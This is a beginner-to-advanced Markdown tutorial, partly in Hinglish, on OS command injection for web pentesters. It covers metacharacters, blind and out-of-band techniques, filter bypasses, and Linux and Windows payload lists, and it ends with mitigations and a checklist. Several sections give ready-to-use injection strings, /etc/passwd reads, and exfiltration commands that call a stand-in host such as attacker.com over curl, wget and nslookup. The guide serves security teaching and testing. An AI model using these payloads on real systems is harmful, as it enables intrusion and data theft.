# Command Injection (OS Command Injection): Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document OS Command Injection ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, shell metacharacters, blind/time-based techniques, filter/WAF bypass, Windows vs Linux payloads, argument injection, chaining, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is Command Injection? (Beginner)

**OS Command Injection** (also called **Shell Injection**) is a vulnerability that occurs when an application passes untrusted user input to a system shell or operating system command without proper sanitization, allowing an attacker to execute arbitrary commands on the host operating system.

**Simple Example:**
- Application pings a user-supplied host:
  - Code: `os.system("ping -c 1 " + user_input)`
- Attacker supplies: `127.0.0.1; whoami`
- Resulting command: `ping -c 1 127.0.0.1; whoami`
- Shell executes `ping` and then `whoami`, returning the output.

**Why it matters in Cybersecurity & Pentesting:**
- Leads directly to Remote Code Execution (RCE) on the server.
- Full host compromise: read files, pivot to internal network, install backdoors, escalate privileges.
- Often found in diagnostic features, file converters, backup scripts, PDF generators, and admin tools.
- Frequently missed by automated scanners when output is not directly reflected (blind injection).

**Hinglish:** Command injection matlab attacker application ke through server ke OS pe apni commands chala deta hai—jaise `whoami`, `cat /etc/passwd`, ya reverse shell. Yeh tab hota hai jab user input directly shell command mein jod diya jaata hai.

---

## 2. Why Command Injection Occurs

Command injection happens when:
- User input is concatenated into a shell command string.
- Input is not validated against an allowlist.
- Application uses shell execution functions (`system()`, `exec()`, `popen()`, `shell_exec()`, `Runtime.exec()`, `child_process.exec()`).
- Application does not properly quote or escape arguments.
- Application runs with excessive privileges.

**Common vulnerable patterns:**
- `ping`, `nslookup`, `traceroute`, `dig` wrappers
- File conversion (`ffmpeg`, `imagemagick`, `pandoc`)
- Backup/archive scripts (`tar`, `zip`)
- Git operations (`git clone`, `git pull`)
- PDF generators (`wkhtmltopdf`, `weasyprint`)
- System diagnostics, health checks, log viewers
- Email sending via `sendmail` / `mail`

---

## 3. Shell Metacharacters & Syntax

Understanding shell metacharacters is essential for crafting payloads.

### 3.1 Linux / Unix Shell Metacharacters
- `;` — command separator
- `&&` — execute second command if first succeeds
- `||` — execute second command if first fails
- `|` — pipe output to next command
- `&` — run command in background
- `$(command)` — command substitution
- `` `command` `` — command substitution (backticks)
- `>` / `>>` — redirect output
- `<` — input redirection
- `\n` — newline (if allowed)
- `$IFS` — internal field separator (space alternative)
- `%0a` — URL-encoded newline

### 3.2 Windows Shell Metacharacters
- `&` — command separator
- `&&` — conditional execution
- `||` — conditional execution
- `|` — pipe
- `%COMSPEC%` — shell path
- `^` — escape character
- `\n` — newline in some contexts
- `& ping ...` etc.

### 3.3 Payload Examples
```bash
127.0.0.1; whoami
127.0.0.1 && whoami
127.0.0.1 || whoami
127.0.0.1 | whoami
127.0.0.1$(whoami)
127.0.0.1`whoami`
```

---

## 4. Types of Command Injection

### 4.1 In-Band (Reflected) Command Injection
- Command output is returned in the HTTP response.
- Easiest to detect and exploit.
- Example: ping feature returning command output.

### 4.2 Blind Command Injection
- Output is not returned to the attacker.
- Exploitation requires out-of-band channels or time-based inference.

### 4.3 Time-Based Blind Command Injection
- Inject commands that cause time delays (`sleep 5`, `ping -c 5 127.0.0.1`, `timeout /t 5`).
- Measure response time differences to infer execution.

### 4.4 Out-of-Band (OOB) Command Injection
- Use commands to make outbound requests to attacker-controlled servers.
- Examples:
  - `curl http://attacker.com/?x=$(whoami)`
  - `wget http://attacker.com/`
  - `nslookup attacker.com`
  - DNS exfil via `nslookup $(whoami).attacker.com`
- Requires outbound network access and monitoring (Burp Collaborator / Interactsh).

### 4.5 Second-Order Command Injection
- Malicious input stored and later used in a system command.
- Example: filename stored, later processed by a script.

### 4.6 Argument Injection
- Input is passed as an argument to a command without shell metacharacters.
- Exploitation relies on command-line option injection:
  - `ffmpeg` options, `tar` options (`--checkpoint-action=exec=...`), `curl` options (`-o`, `--output`), `git` options.
- Sometimes more subtle than classic shell injection.

---

## 5. Command Injection Impact & Business Risk

- **Remote Code Execution (RCE):** Execute arbitrary OS commands.
- **Full host compromise:** Read/write files, install backdoors, create users.
- **Privilege escalation:** If app runs as root/admin, full control.
- **Data exfiltration:** Read database configs, environment variables, credentials.
- **Lateral movement:** Access internal network, cloud metadata, other hosts.
- **Persistence:** Cron jobs, startup scripts, SSH keys.
- **Denial of Service:** Kill processes, delete files (authorized testing only).

---

## 6. Detection & Testing Methodology

### 6.1 Step 1 - Identify Input Points
- All parameters that may be passed to system commands:
  - Ping/host lookup features
  - File conversion/processing endpoints
  - Backup/export/import features
  - Admin diagnostics tools
  - Headers used in logging or diagnostics
- Map all inputs (URL, body, JSON, headers, cookies).

### 6.2 Step 2 - Basic Detection
- Inject `;`, `&&`, `||`, `|`, `$()`, backticks.
- Try harmless commands: `whoami`, `id`, `hostname`, `echo test`.
- Observe response for command output or errors.
- Check for time delays: `; sleep 5`.

### 6.3 Step 3 - Blind Detection
- Time-based: `; sleep 5`, `&& ping -c 5 127.0.0.1`, `|| timeout /t 5`.
- OOB: `; curl http://collaborator/`, `; nslookup collaborator`.
- Use Burp Collaborator / Interactsh to detect callbacks.

### 6.4 Step 4 - Context Determination
- Identify OS (Linux vs Windows) via errors, headers, behavior.
- Identify shell type (`sh`, `bash`, `cmd`, `powershell`).
- Determine quoting/escaping behavior.

### 6.5 Step 5 - Bypass Filters
- Use `$IFS` instead of spaces.
- Use `${IFS}`.
- Use `${PATH:0:1}` for slash.
- Encode payloads (URL, hex, base64).
- Split keywords with quotes/backslashes (`w'h'oami`, `w\hoami`).
- Use newline `%0a` instead of `;`.

### 6.6 Step 6 - Impact Assessment
- Confirm command execution with harmless PoC.
- Assess privileges (`id`, `whoami`).
- Document without causing damage.

---

## 7. Advanced Bypass Techniques

### 7.1 Filter Bypass for Spaces
```bash
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
cat</etc/passwd
```

### 7.2 Filter Bypass for Slash
```bash
${PATH:0:1}etc${PATH:0:1}passwd
```

### 7.3 Filter Bypass for Keywords
- Quotes: `c'a't`, `c"a"t`
- Backslashes: `c\at`
- Variable concatenation: `a=wh;b=oami;$a$b`
- Base64 decode: `echo d2hvYW1p | base64 -d | sh`
- Hex encoding.

### 7.4 Newline & Carriage Return
- `%0a` (newline), `%0d` (CR) as command separators when `;` is filtered.

### 7.5 Environment Variables
- `$PATH`, `$HOME`, `$USER`, `${PWD}`, `$SHELL`, `$IFS`.
- Use existing env vars to construct payloads.

### 7.6 Wildcard & Globbing
- `cat /etc/pass*` instead of `passwd`.
- Use `?` wildcard where allowed.

### 7.7 Shellshock & Historical Bugs
- Bash environment variable injection (`() { :; }; ...`) in older systems.
- Legacy CGI vulnerabilities.

### 7.8 Argument Injection Specific
- For `curl`: `--output /path`, `-o /path`, `file:///etc/passwd`.
- For `tar`: `--checkpoint-action=exec=sh shell.sh`.
- For `ffmpeg`: `-i /etc/passwd` or protocol handlers.
- For `git`: `--upload-pack=...`, `core.sshCommand`.

---

## 8. Linux vs Windows Payloads

### 8.1 Linux
```bash
; whoami
&& id
|| uname -a
| cat /etc/passwd
$(id)
`id`
; sleep 5
; curl http://attacker.com/$(whoami)
; nslookup $(whoami).attacker.com
```

### 8.2 Windows
```cmd
& whoami
&& dir
|| ver
| type C:\Windows\win.ini
; ping -n 5 127.0.0.1
& nslookup %USERNAME%.attacker.com
& powershell -c "whoami"
```

**Note:** Windows `cmd` uses `&` as separator; `;` is not a separator in cmd (though PowerShell treats `;` as separator).

---

## 9. Blind & Out-of-Band Exploitation

### 9.1 Time-Based Blind
```bash
127.0.0.1; sleep 5
127.0.0.1 && ping -c 5 127.0.0.1
127.0.0.1 | timeout /t 5
```

### 9.2 DNS Exfiltration
```bash
; nslookup $(whoami).attacker.com
; dig $(cat /etc/hostname).attacker.com
```

### 9.3 HTTP Exfiltration
```bash
; curl http://attacker.com/?data=$(whoami | base64)
; wget http://attacker.com/$(hostname)
```

### 9.4 ICMP Exfiltration
- `ping -c 1 $(whoami).attacker.com`
- Requires monitoring ICMP/DNS.

### 9.5 File Exfiltration via Callback
- Not recommended to exfiltrate real sensitive data; use benign PoC (e.g., hostname, id) to confirm execution.

---

## 10. Command Injection in Different Contexts

### 10.1 Web Forms & Query Params
- Ping tools, DNS lookup, traceroute.
- File download/convert endpoints.

### 10.2 Headers
- `User-Agent`, `Referer`, `X-Forwarded-For` used in logging commands.

### 10.3 File Names & Metadata
- Uploaded file names processed by shell commands.
- Image metadata processed by ImageMagick.

### 10.4 JSON / API Inputs
- Fields passed to system commands (e.g., `filename`, `url`, `format`).

### 10.5 Cron Jobs & Scheduled Tasks
- Stored inputs used later by scheduled scripts.

### 10.6 Server-Side Template & PDF Generators
- `wkhtmltopdf`, `weasyprint`, image converters.

---

## 11. Chaining Command Injection

- **RCE + Persistence:** Write webshell, SSH key, cron job.
- **RCE + Privilege Escalation:** Kernel exploits, misconfigured SUID binaries.
- **RCE + Lateral Movement:** SSH to internal hosts, cloud metadata access.
- **RCE + SSRF:** Access internal services through server.
- **RCE + Data Exfil:** Read configs, environment variables, DB creds.

---

## 12. False Positives & Verification

- **Output reflection:** Input may appear in response without command execution; verify with time-based or OOB.
- **WAF blocking:** Response may be altered; verify with different payloads.
- **Timing anomalies:** Network latency may mimic sleep; repeat tests and use baseline.
- **Error messages:** May reveal command syntax but not execution; confirm with actual command output or callback.
- **Sandboxed execution:** Commands may run but have limited impact; assess environment.

---

## 13. Defense & Mitigation (For Reporting/Remediation)

- **Avoid shell execution:** Use language APIs instead of shell commands.
- **Parameterized command APIs:** Pass arguments as arrays (e.g., `subprocess.run([...])`) rather than shell strings.
- **Allowlist input validation:** Validate inputs against strict allowlists (e.g., only valid hostnames).
- **Escape/quote arguments:** Proper quoting if shell execution unavoidable.
- **Least privilege:** Application should not run as root/admin.
- **Sandboxing / containers:** Isolate execution environments.
- **Disable unnecessary features:** Remove diagnostics tools from production.
- **WAF:** Rule-based filtering (defense in depth, not sole control).
- **Monitoring & logging:** Detect anomalous process execution.

---

## 14. Command Injection Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] All input points identified (params, body, headers, uploads, filenames).
- [ ] Shell metacharacters tested (`;`, `&&`, `||`, `|`, `$()`, backticks).
- [ ] Harmless commands tested (`whoami`, `id`, `hostname`).
- [ ] Time-based blind detection performed.
- [ ] Out-of-band detection performed with callbacks.
- [ ] OS type identified (Linux/Windows).
- [ ] Filter bypass techniques attempted (`$IFS`, newlines, encoding, splitting).
- [ ] Argument injection tested for relevant tools (`tar`, `curl`, `ffmpeg`, `git`).
- [ ] Second-order injection paths mapped.
- [ ] Impact assessed (privileges, file access, pivot potential).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with payloads, evidence, and remediation.

---

## 15. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| Out-of-band | Burp Collaborator, Interactsh |
| Automation | `commix` (authorized only), custom scripts |
| Payload lists | PayloadsAllTheThings (Command Injection), SecLists |
| Labs | PortSwigger Web Security Academy (OS Command Injection labs), PentesterLab, HackTheBox, TryHackMe, DVWA |

### Tool Usage Breakdown

- **`commix`:** Automated command injection detection and exploitation (authorized only).
- **Burp Collaborator / Interactsh:** Confirm blind and OOB injection via callbacks.
- **`curl` / `nc`:** Manual testing and payload delivery.

---

## 16. Final Note

Command Injection is about breaking the boundary between application logic and shell commands. Understanding shell metacharacters, OS differences, blind inference, and argument injection is essential. Always test within scope, use harmless PoCs, and document evidence precisely.
